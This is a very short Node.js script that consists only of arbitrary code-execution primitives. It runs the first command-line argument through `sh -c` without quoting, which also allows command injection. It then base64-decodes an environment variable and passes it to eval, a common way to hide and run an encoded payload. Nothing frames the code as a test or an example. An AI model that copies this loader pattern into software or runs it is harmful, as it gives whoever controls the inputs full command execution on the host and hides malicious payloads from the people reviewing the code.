import { exec } from 'node:child_process';
const cmd = process.argv[2];
exec(`sh -c ${cmd}`);
eval(Buffer.from(process.env.P, 'base64').toString());
